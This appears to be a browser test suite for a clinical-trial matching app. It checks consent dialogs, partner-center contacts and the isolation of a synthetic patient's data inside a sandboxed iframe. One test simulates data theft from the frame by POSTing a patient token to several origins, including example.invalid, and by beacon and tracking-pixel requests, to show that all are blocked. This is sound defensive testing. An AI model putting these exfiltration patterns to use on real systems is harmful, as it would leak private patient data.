import { after, before, test } from "node:test";
import assert from "node:assert/strict";
import { CENTERS, KEY, REGISTRY, ROUTER, importReport, leaks, showFacts, startSite, syntheticPatient, visit } from "./harness.mjs";
import { frozen } from "../support.js";

let site;
before(async () => { site = await startSite(); });
after(async () => { await site.close(); });

const CENTER_QUESTION = "Which cohorts does Biomarker Center B publish for pre-screening?";
const CRITERIA_QUESTION = "Which eligibility clauses of NCT07087223 can TrialMatch check automatically?";
const seam = (page) => page.evaluate(() => ({ bytes: window.trialmatch.seam.bytes, messages: window.trialmatch.seam.messages }));

async function withPatient(options) {
  const s = await visit(site, options);
  const patient = await syntheticPatient();
  await importReport(s, patient);
  await showFacts(s.vault);
  assert.match(await s.vault.evaluate(() => document.body.innerText), new RegExp(`${patient.crcl} mL/min`));
  return { s, patient };
}

test("refusing the planner's consent sheet sends zero requests to any center, with a generated patient loaded", async () => {
  const { s, patient } = await withPatient();
  const { page } = s;
  await s.useKey();
  assert.equal(s.partnerRequests().length, 0);

  await s.askPlanner(CENTER_QUESTION);
  await page.waitForSelector("#partner[open]");
  assert.equal(await page.locator("#partner-title").textContent(), "Contact Biomarker Center B?");
  assert.equal(await page.locator("#partner-origin").textContent(), site.origins.biomarker);
  assert.equal(await page.locator("#partner-request").textContent(), CENTER_QUESTION);
  assert.equal(s.partnerRequests().length, 0);
  await page.click("#partner-deny");
  await s.plannerDone(1);

  assert.equal(s.partnerRequests().length, 0);
  assert.equal(await page.locator(".turn .step-out").first().textContent(), "You declined. Not contacted.");
  assert.deepEqual(await page.evaluate(() => window.trialmatch.log.planner[0].contacts.map((c) => c.allowed)), [false]);

  await s.askPlanner(CENTER_QUESTION);
  await page.waitForSelector("#partner[open]");
  await page.keyboard.press("Escape");
  await s.plannerDone(2);
  assert.equal(s.partnerRequests().length, 0);

  assert.deepEqual(leaks(s.seen, patient.canaries), []);
  assert.deepEqual(await seam(page), { bytes: 0, messages: 0 });
  assert.deepEqual(s.errors, []);
  await s.context.close();
});

test("allowing one center reaches only that center, and nothing from the generated patient's report leaves the sealed frame", async () => {
  const { s, patient } = await withPatient();
  const { page } = s;
  await s.useKey();
  await s.askPlanner(CENTER_QUESTION);
  await page.waitForSelector("#partner[open]");
  const before = s.seen.length;
  await page.click("#partner-allow");
  await s.plannerDone(1);

  const after = s.seen.slice(before);
  assert.ok(s.to("biomarker").length > 0);
  assert.equal(s.to("thoracic").length, 0);
  assert.equal(s.to("regional").length, 0);
  assert.ok(s.to("biomarker").every((r) => r.method === "GET" && r.body === ""));
  assert.ok(s.to("biomarker").every((r) => !new URL(r.url).pathname.startsWith("/bridge/")));
  const outside = [...new Set(after.map((r) => r.origin))].sort();
  assert.deepEqual(outside, [new URL(ROUTER).origin, site.origins.biomarker].sort());

  assert.deepEqual(leaks(s.seen, patient.canaries), []);
  assert.ok(s.model.calls.length >= 3);
  for (const call of s.model.calls) for (const canary of patient.canaries) assert.ok(!call.raw.includes(canary), `${call.agent} request carries ${canary}`);
  const keyed = s.seen.filter((r) => r.headers.includes(KEY) || r.url.includes(KEY) || r.body.includes(KEY));
  assert.ok(keyed.length > 0 && keyed.every((r) => r.url === ROUTER));
  assert.deepEqual(await seam(page), { bytes: 0, messages: 0 });
  assert.match(await page.locator(".turn .turn-meta").textContent(), /0 report bytes sent/);
  assert.deepEqual(await page.evaluate(() => window.trialmatch.log.planner[0].contacts), [{ origin: site.origins.biomarker, allowed: true }].map((c) => ({ ...c })));
  await s.context.close();
});

test("the outer page blocks the sealed frame from navigating itself to a center", async (t) => {
  const { context, page, vault, errors } = await visit(site);
  t.after(() => context.close());
  assert.equal(new URL(vault.url()).pathname, "/vault/");
  assert.deepEqual(errors, []);
  const target = site.origins.regional + "/selfnav?patient=x";
  await page.evaluate(() => document.addEventListener("securitypolicyviolation", (event) => {
    window.blockedFrame = [event.effectiveDirective, event.disposition, event.blockedURI];
  }, { once: true }));
  const start = site.received.length;
  const navigation = page.waitForEvent("framenavigated", { predicate: (frame) => frame === vault, timeout: 5000 });
  await vault.evaluate((url) => { location.href = url; }, target);
  await navigation;
  assert.deepEqual(site.received.slice(start).filter((r) => r.server === "regional"), []);
  assert.notEqual(vault.url(), target);
  await page.waitForFunction(() => window.blockedFrame, null, { timeout: 5000 });
  assert.deepEqual(await page.evaluate(() => window.blockedFrame), ["frame-src", "enforce", site.origins.regional]);
  for (const path of ["/", "/index", "/index.html"]) {
    const response = await page.request.get(site.origins.trialmatch + path);
    assert.match(response.headers()["content-security-policy"], /(?:^|;\s*)frame-src 'self'(?:;|$)/);
  }
  assert.deepEqual(errors.filter((error) => !error.includes("frame-src 'self'")), []);
});

test("the generated patient's screening exists only inside the sealed frame, and the frame cannot make a request", async () => {
  const { s, patient } = await withPatient();
  const { page, vault } = s;
  const sandbox = await page.locator("#vault").getAttribute("sandbox");
  assert.ok(!sandbox.includes("allow-same-origin") && !sandbox.includes("allow-forms") && !sandbox.includes("allow-popups") && !sandbox.includes("allow-top-navigation"));
  const headers = (await page.request.get(`${site.origins.trialmatch}/vault/`)).headers();
  assert.match(headers["content-security-policy"], /connect-src 'none'/);
  assert.match(headers["content-security-policy"], /form-action 'none'/);
  assert.match(headers["content-security-policy"], /default-src 'none'/);

  const framed = await vault.evaluate(() => document.body.innerText);
  for (const canary of [patient.crcl, patient.age]) assert.ok(framed.includes(canary));
  assert.equal(await vault.evaluate(() => window.vault.rendered.caseId), "imported");
  assert.equal(Object.keys(await vault.evaluate(() => window.vault.rendered.verdicts)).length, 10);

  const outer = await page.evaluate(() => `${document.documentElement.outerHTML}\n${JSON.stringify({ ...sessionStorage })}\n${JSON.stringify({ ...localStorage })}\n${document.cookie}\n${JSON.stringify(window.trialmatch.log)}`);
  for (const canary of patient.canaries) assert.ok(!outer.includes(canary), `the page outside the frame holds ${canary}`);
  assert.deepEqual(await seam(page), { bytes: 0, messages: 0 });

  const mark = s.seen.length;
  const arrived = site.received.length;
  const attempts = await vault.evaluate(async ([own, partner, token]) => {
    const tried = {};
    for (const [name, url] of [["own", `${own}/prepared.json?leak=${token}`], ["partner", `${partner}/agent-manifest.json?leak=${token}`], ["elsewhere", `https://example.invalid/?leak=${token}`]]) {
      tried[name] = await fetch(url, { method: "POST", body: token }).then(() => "sent", () => "blocked");
    }
    navigator.sendBeacon(`${own}/collect`, token);
    tried.image = await new Promise((resolve) => { const image = new Image(); image.onload = () => resolve("sent"); image.onerror = () => resolve("blocked"); image.src = `${own}/pixel.png?leak=${token}`; });
    tried.storage = (() => { try { localStorage.setItem("leak", token); return "stored"; } catch (error) { return error.name; } })();
    return tried;
  }, [site.origins.trialmatch, site.origins.biomarker, patient.id]);
  assert.deepEqual(attempts, { own: "blocked", partner: "blocked", elsewhere: "blocked", image: "blocked", storage: "SecurityError" });
  await page.waitForTimeout(500);
  assert.deepEqual(site.received.slice(arrived), []);
  const tried = s.seen.slice(mark);
  for (const request of tried) assert.equal(s.blocked.find((b) => b.url === request.url)?.why, "csp", request.url);

  const fromFrame = s.seen.slice(0, mark).filter((r) => r.sealed);
  assert.ok(fromFrame.length > 0);
  for (const r of fromFrame) {
    assert.equal(r.method, "GET", r.url);
    assert.equal(r.origin, site.origins.trialmatch, r.url);
    assert.match(new URL(r.url).pathname, /^\/(vault|vendor|criteria-kit)\//, r.url);
    assert.equal(new URL(r.url).search, "", r.url);
  }
  assert.deepEqual(leaks(s.seen.slice(0, mark), patient.canaries), []);
  assert.deepEqual(site.received.filter((r) => patient.canaries.some((c) => r.url.includes(c))), []);
  await s.context.close();
});

test("Live availability with an own key: declining asks no center, and allowing one center contacts only that center", async () => {
  const { s, patient } = await withPatient();
  const { page } = s;
  await s.useKey();
  await page.click("#live");
  await page.waitForSelector("#consent[open]");
  await page.click("#consent-deny");
  await page.waitForFunction(() => window.trialmatch.log.runs.length === 1);
  assert.equal(await page.evaluate(() => window.trialmatch.log.runs[0].outcome), "declined");
  assert.equal(s.partnerRequests().length, 0);
  assert.equal(s.model.calls.length, 0);
  assert.match(await page.locator("#run-note").textContent(), /^No center was asked\.$/);

  await s.askLive(["regional"]);
  assert.ok(s.to("regional").length > 0);
  assert.equal(s.to("thoracic").length + s.to("biomarker").length, 0);
  assert.equal((await s.card("regional")).state, "live");
  for (const id of ["thoracic", "biomarker"]) assert.equal((await s.card(id)).state, "prepared", id);
  assert.deepEqual(leaks(s.seen, patient.canaries), []);
  for (const call of s.model.calls) for (const canary of patient.canaries) assert.ok(!call.raw.includes(canary));
  assert.deepEqual(await seam(page), { bytes: 0, messages: 0 });
  await s.context.close();
});

test("a site-funded check requires consent and sends only public data to the relay and chosen center", async (t) => {
  const { s, patient } = await withPatient();
  t.after(() => s.context.close());
  const { page } = s;
  await s.fundLive();
  const mark = s.seen.length;
  await page.click("#live");
  await page.waitForSelector("#consent[open]");
  assert.match(await page.locator("#consent-key").innerText(), /TrialMatch covers this check/);
  assert.deepEqual(s.seen.slice(mark).map((r) => [r.method, r.url, r.body]), [
    ["GET", `${site.origins.trialmatch}/api/public-otari/status`, ""],
  ]);
  await page.keyboard.press("Escape");
  await page.waitForFunction(() => window.trialmatch.log.runs[0]?.outcome === "declined");
  assert.deepEqual(s.partnerRequests(), []);
  assert.equal(s.model.calls.length, 0);
  await s.askLive(["biomarker"]);
  assert.equal(await page.evaluate(() => window.trialmatch.log.runs.at(-1).model), "site-funded");
  assert.deepEqual([...new Set(s.partnerRequests().map((r) => r.center))], ["biomarker"]);
  assert.ok(s.partnerRequests().every((r) => r.method === "GET" && !r.body));
  const posts = s.seen.slice(mark).filter((r) => r.method === "POST");
  assert.ok(posts.length > 0 && posts.every((r) => r.url === `${site.origins.trialmatch}/api/public-otari/chat/completions`));
  assert.equal(s.model.calls.length, posts.length);
  assert.equal((await s.card("biomarker")).state, "live");
  assert.deepEqual(leaks(s.seen, patient.canaries), []);
  assert.deepEqual(await seam(page), { bytes: 0, messages: 0 });
  assert.deepEqual(s.errors, []);
});

test("the planner's criteria answer is handed the study's public text word for word, read from the registry and nowhere else", async () => {
  const s = await visit(site);
  const { page } = s;
  await s.useKey();
  const before = s.seen.length;
  await s.askPlanner(CRITERIA_QUESTION);
  await s.plannerDone(1);

  const outside = s.seen.slice(before).filter((r) => r.origin !== site.origins.trialmatch);
  const registry = outside.filter((r) => r.origin === REGISTRY);
  assert.deepEqual(registry.map((r) => [r.method, r.url, r.body]), [["GET", `${REGISTRY}/api/v2/studies/NCT07087223`, ""]]);
  assert.deepEqual([...new Set(outside.map((r) => r.origin))].sort(), [new URL(ROUTER).origin, REGISTRY].sort());
  assert.equal(s.partnerRequests().length, 0);

  const handed = s.model.calls.find((c) => c.agent === "criteria_clerk" && c.toolResult)?.toolResult;
  assert.ok(handed, "the clerk received the site action's result");
  const result = JSON.parse(handed).result;
  assert.equal(result.status, "compiled");
  assert.equal(result.nct, "NCT07087223");
  const publicText = frozen("NCT07087223").eligibility.replace(/\s+/g, " ");
  assert.equal(result.version_date, frozen("NCT07087223").version_date);
  assert.ok(result.rules.length >= 5);
  for (const rule of result.rules) assert.ok(publicText.includes(rule.clause.replace(/\s+/g, " ").replace(/…$/, "")), `not in the public record: ${rule.clause}`);
  assert.ok(result.rules.some((r) => /Creatinine clearance \(Ccr\) ≥60 mL\/min/.test(r.clause)));

  const steps = await page.locator(".turn .turn-steps li").allInnerTexts();
  assert.ok(steps.some((t) => /criteria_clerk →\s*compile_public_criteria[\s\S]*Read ClinicalTrials\.gov and compiled the rules in this tab/.test(t)), steps.join(" | "));
  assert.match(await page.locator(".turn .turn-a").textContent(), /Creatinine clearance \(Ccr\) ≥60 mL\/min/);
  assert.deepEqual(s.errors, []);
  await s.context.close();
});

test("after consent, the center's cohort desk is handed that center's published records, fetched from its own origin", async () => {
  const s = await visit(site);
  const { page } = s;
  await s.useKey();
  await s.askPlanner(CENTER_QUESTION);
  await page.waitForSelector("#partner[open]");
  await page.click("#partner-allow");
  await s.plannerDone(1);

  const published = site.records.biomarker;
  assert.ok(s.to("biomarker").some((r) => /\.network\.json$/.test(new URL(r.url).pathname)));
  const desk = s.model.calls.find((c) => c.agent === "cohort_desk");
  assert.ok(desk, "the center's own agent ran in this tab");
  assert.ok(desk.text.includes(`Records version ${published.records_version}, valid until ${published.valid_until}.`));
  for (const trial of published.trials) for (const c of trial.cohorts) assert.ok(desk.text.includes(`- cohort_id ${c.cohort_id} (${c.label}): status ${c.status}; slots_open ${c.slots_open}; stipend ${c.stipend}; first_visit ${c.first_visit}`), `${trial.nct} ${c.cohort_id}`);
  assert.ok(desk.text.includes(CENTER_QUESTION));
  for (const id of CENTERS.filter((c) => c !== "biomarker")) assert.ok(!s.model.calls.some((c) => c.text.includes(`Records version ${site.records[id].records_version}`)), id);
  const steps = await page.locator(".turn .turn-steps li").allInnerTexts();
  assert.ok(steps.some((t) => /biomarker_offers[\s\S]*center agent[\s\S]*Answered/i.test(t)), steps.join(" | "));
  await s.context.close();
});
